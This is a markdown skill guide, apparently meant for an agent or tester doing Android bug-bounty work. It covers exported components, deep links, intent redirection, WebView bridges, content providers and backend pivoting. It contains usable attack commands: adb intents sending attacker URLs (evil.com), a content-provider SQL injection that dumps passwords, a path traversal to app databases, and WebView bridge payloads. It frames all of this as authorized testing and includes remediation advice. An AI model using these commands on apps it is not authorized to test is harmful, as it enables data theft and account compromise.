---
name: android-components-network
description: >-
  Attack an Android app's exposed surface: exported activities, services, receivers
  and providers, deep links and App Links, intent injection/redirection,
  PendingIntent hijack, WebView exploitation, content-provider SQLi/traversal,
  network security config, and chaining the app into its backend API. Use when the
  manifest shows exported components, intent-filters, deep-link schemes, a WebView
  or providers. Decompilation is in `android-static-analysis`; runtime hooking is in
  `android-dynamic-analysis`.
---

# Android Components & Network Surface

An Android app's attack surface to *other apps* (IPC via intents/providers) and to
the *network* (deep links, WebViews, the backend API). Start from the decoded
`AndroidManifest.xml` (`android-static-analysis`). Run `methodology` first. Test on
your own device/emulator; prove impact against your own data or a second test app.

> A component is exported if `android:exported="true"` **or** it has an
> intent-filter and no explicit `exported="false"` (pre-Android-12 default).
> Android 12+ requires explicit `exported` — but many apps still ship `true`.

---

## 1. Enumerate the attack surface

```bash
# from the decoded manifest (apktool output):
grep -E '<(activity|service|receiver|provider)' out_apktool/AndroidManifest.xml
grep -B2 -A6 'android:exported="true"' out_apktool/AndroidManifest.xml
# live, on device:
adb shell dumpsys package com.target.app | grep -A3 -iE 'Activity|Service|Provider|Receiver'
# drozer is the classic surface-mapper:
drozer console connect
# > run app.package.attacksurface com.target.app
```
For each exported component note: does it accept `extras`/`data` that flow into a
sensitive sink (WebView, file op, another intent, a DB query, a privileged action)?

## 2. Exported activities & intent injection/redirection

```bash
# launch an exported activity directly, passing attacker-controlled extras/data:
adb shell am start -n com.target.app/.SomeActivity -e url "https://evil.com" \
  --es token "x" -d "target://open?next=https://evil.com"
```
- **Intent redirection ("confused deputy"):** an exported activity reads an Intent/
  URI from its extras and `startActivity()`s or loads it — you supply an intent that
  reaches a *non-exported, privileged* component or an attacker URL. High when it
  reaches an internal component or leaks a token.
- **Privileged action without auth:** exported activity performs a state change
  (reset PIN, add device, change settings) reachable by any installed app.

**Explicit intents skip the host check.** The hosts in an intent-filter (and App Links
verification) only decide which app opens a normal link. Another app can name the
exported activity directly and send any URL, so the app's own code must check it:
```bash
adb shell am start -n com.target.app/.MainActivity \
  -a android.intent.action.VIEW -d "https://YOUR-HOST/poc.html"
```
What the Android version changes (test on a current one, not only on an old emulator):

| Version | Effect |
|---|---|
| 9 and older | a background app can open the target by itself |
| 10+ | the attacking app must be visible, or hold "Display over other apps" |
| 13 | an intent that matches no filter is blocked if the **target** app has targetSdk 33+. The attacking app's targetSdk does not matter |
| 14 | that block is off by default in AOSP (`@Disabled`, b/274147456) |

`adb shell` is not a normal app: it can start things from the background. Confirm with
a small test app before writing "any installed app" in a report.
A link in a browser needs no malicious app and is the stronger vector, so look first
for a custom scheme with no fixed host (`target://YOUR-HOST/poc.html`). Many programs
exclude bugs that need a malicious app: read the rules.

## 3. Deep links & App Links

```bash
adb shell am start -a android.intent.action.VIEW -d "target://path?param=INJECT"
adb shell am start -a android.intent.action.VIEW -d "https://app.target.com/open?url=INJECT"
```
- **Scheme/host validation gaps:** custom scheme `target://` with weak host checks,
  or `http(s)` App Link whose `autoVerify` isn't enforced → hijack.
- **Parameter injection:** the deep-link param flows into a WebView `loadUrl`, an
  intent, a file op, or the backend → open redirect / WebView XSS / SSRF-via-app.
- **Intent redirection via deep link:** `target://webview?url=https://evil.com` →
  app loads attacker content in its (often over-privileged) WebView.
Encoding bypasses (`%2f`, `\`, unicode, double-encode) often defeat the host check
while the component still navigates.

## 4. Services, receivers, PendingIntents

- Exported **service**: `adb shell am startservice ...` to trigger privileged work,
  or bind and call it from a malicious app.
- Exported **broadcast receiver**: `adb shell am broadcast -a com.target.ACTION
  --es data INJECT` → inject into whatever the receiver does; sticky/implicit
  broadcasts can leak data to any listener.
- **PendingIntent hijack:** an app hands out a mutable PendingIntent with an empty
  base Intent → a malicious app fills it in and runs an action with the victim app's
  identity/permissions. Look for `FLAG_MUTABLE` / pre-Android-12 implicit PIs.

## 5. WebView exploitation

High-value: WebViews mix web content with native privileges.

```
addJavascriptInterface(obj,"x") + JS-enabled + attacker-controlled content
   → JS calls x.<method>() into native; historically Reflection→Runtime.exec RCE,
     still a native-bridge RCE if the exposed object is powerful (file, intent, creds)
setJavaScriptEnabled(true) + loadUrl(untrusted)         → XSS in app context
setAllowFileAccess / setAllowFileAccessFromFileURLs /
   setAllowUniversalAccessFromFileURLs + file:// load   → read app-private files
   (steal cookies/tokens/DBs) and bypass same-origin
loadUrl("javascript:...") with injected input           → XSS
content:// / intent:// loads inside the WebView          → provider access / redirection
```
Reach the WebView via a deep link or exported activity that passes a URL. Proof =
JS executing in the app's WebView, a native-bridge method invoked from attacker JS,
or a private file exfiltrated.

### List every bridge method, then pick the worst one

Loading your page in the WebView is only the entry, and it is the part others report
too. The severity comes from what the bridge gives to that page:

1. List all handlers: `@JavascriptInterface` methods, or in React Native the
   `switch`/`if` on `JSON.parse(data).type` inside `onMessage`.
2. Rank them: returns a token or user data → sends a request as the user → reads a
   file → writes a file → opens a URL or intent → only changes the UI.
3. Does the handler check which page sent the message? `addJavascriptInterface` exposes
   the object to **every frame**, so an iframe or an XSS on an allowed page reaches it too.

React Native specifics:
- `originWhitelist` allows every `http://` and `https://` site by default.
- `onShouldStartLoadWithRequest` that blocks a few URLs is a denylist: any other host loads.
- Test from your page: `window.ReactNativeWebView.postMessage(JSON.stringify({type:'X',data:{}}))`

**File-write handler** (`DocumentDirectoryPath + '/' + data.path`): try `../`. A harmless
file in `files/` proves a write, not traversal. To claim traversal, write a new marker
file outside `files/` (e.g. `../cache/poc.txt`) on your own device. To claim more, show
the app using data you wrote (AsyncStorage is in `databases/RKStorage`; back it up first).

**One report, strongest impact first.** "Exported activity opens any URL" is often known
already, and a later report on the same entry is closed as a duplicate even with a new
sink. Put the bridge impact in the title and first line, not in a follow-up.

## 6. Content providers

```bash
# exported (or grantUriPermission) provider — query / read / write without the app:
adb shell content query --uri content://com.target.app.provider/users
# SQL injection in selection/projection (provider builds SQL from your input):
adb shell content query --uri content://com.target.app.provider/users \
  --where "1=1) UNION SELECT password FROM creds--"
# path traversal via openFile():
adb shell content read --uri content://com.target.app.provider/files/../../databases/app.db
```
Signals: exported provider, `android:grantUriPermissions="true"`, a `query()`/
`openFile()` that concatenates the URI/selection. Proof = reading another app's
data, dumping a table via UNION, or traversing to app-private files.

## 7. Network security config & cleartext

From `res/xml/*` + runtime (`android-dynamic-analysis`): `cleartextTrafficPermitted="true"`
or missing config (MitM on HTTP), `trust-anchors` trusting user CAs (easier MitM),
no pinning. Report with a demonstrated intercept, not just the config line.

## 8. Chain into the backend API (the high-value pivot)

The endpoints, tokens, and request shapes recovered statically
(`android-static-analysis`) or by intercepting traffic (`android-dynamic-analysis`)
are a backend API — frequently missing the server-side authz the app UI implies.
Hand the host + routes + a captured token to `api-discovery-testing` and
`api-auth-authorization` (BOLA/BFLA/broken-auth). Mobile backends are a top source
of unauthenticated/under-authorized APIs.

---

## Validation gates

| Class | Proof |
|---|---|
| exported component | a second app / adb triggers a privileged action or data access |
| deep link | injected param reaches a sink (WebView/intent/file/API) with impact |
| intent redirection | your intent reaches a non-exported/privileged component |
| WebView | attacker JS executes in-app **and** a bridge method returns data or acts, or a private file is exfiltrated |
| content provider | another app's data read, SQLi dump, or traversal to private files |
Reachability alone isn't the finding — show the data/action it yields.

## Remediation (concise)

Set `exported="false"` unless a component must be public; validate every incoming
Intent/URI (scheme, host, and that redirect targets are allow-listed); never load
untrusted URLs in a WebView, disable `addJavascriptInterface`/file access unless
required, and scope the bridge; use parameterized queries and canonicalize paths in
providers; make PendingIntents immutable/explicit; enforce a networkSecurityConfig
with pinning and no cleartext; enforce authorization server-side on the API.

## Handoffs

- Acquisition, manifest/code review, hardcoded secrets → `android-static-analysis`.
- Running the app, pinning/root bypass, runtime storage dumps → `android-dynamic-analysis`.
- Testing the backend API the app talks to → `api-discovery-testing` / `api-auth-authorization`.
- WebView XSS payload craft → `web-client-side`. Verify-or-kill → `methodology`. Write-up → `reporting`.
